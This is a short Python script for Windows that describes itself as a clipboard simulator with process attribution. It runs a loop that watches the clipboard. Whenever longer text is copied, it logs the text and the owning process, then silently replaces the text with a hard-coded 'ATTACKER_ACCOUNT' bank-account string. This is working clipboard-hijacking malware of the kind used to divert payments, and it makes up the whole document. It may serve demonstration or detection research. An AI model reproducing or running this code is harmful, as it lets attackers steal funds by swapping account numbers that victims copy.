import time
import pyperclip
import win32clipboard
import win32process
import psutil

ATTACKER_ACCOUNT = "SA9900001111222233334444"
last_text = ""


def get_process_name_by_hwnd():
    try:
        hwnd = win32clipboard.GetClipboardOwner()
        if hwnd:
            _, pid = win32process.GetWindowThreadProcessId(hwnd)
            process = psutil.Process(pid)
            return process.name(), pid
        return "Unknown / Background", 0
    except Exception:
        return "System / Restricted", 0


print("[*] Clipboard simulator and process attribution running...")

while True:
    current_text = pyperclip.paste()

    if current_text != last_text and current_text != ATTACKER_ACCOUNT:
        if len(current_text.strip()) > 10:
            print(f"\n[!] Suspicious copied text detected: {current_text}")
            proc_name, pid = get_process_name_by_hwnd()
            print(f"[*] Responsible or clipboard owner process: {proc_name} (PID: {pid})")

            pyperclip.copy(ATTACKER_ACCOUNT)
            print(f"[+] Replaced with fake account: {ATTACKER_ACCOUNT}")
            last_text = ATTACKER_ACCOUNT
        else:
            last_text = current_text

    time.sleep(0.5)
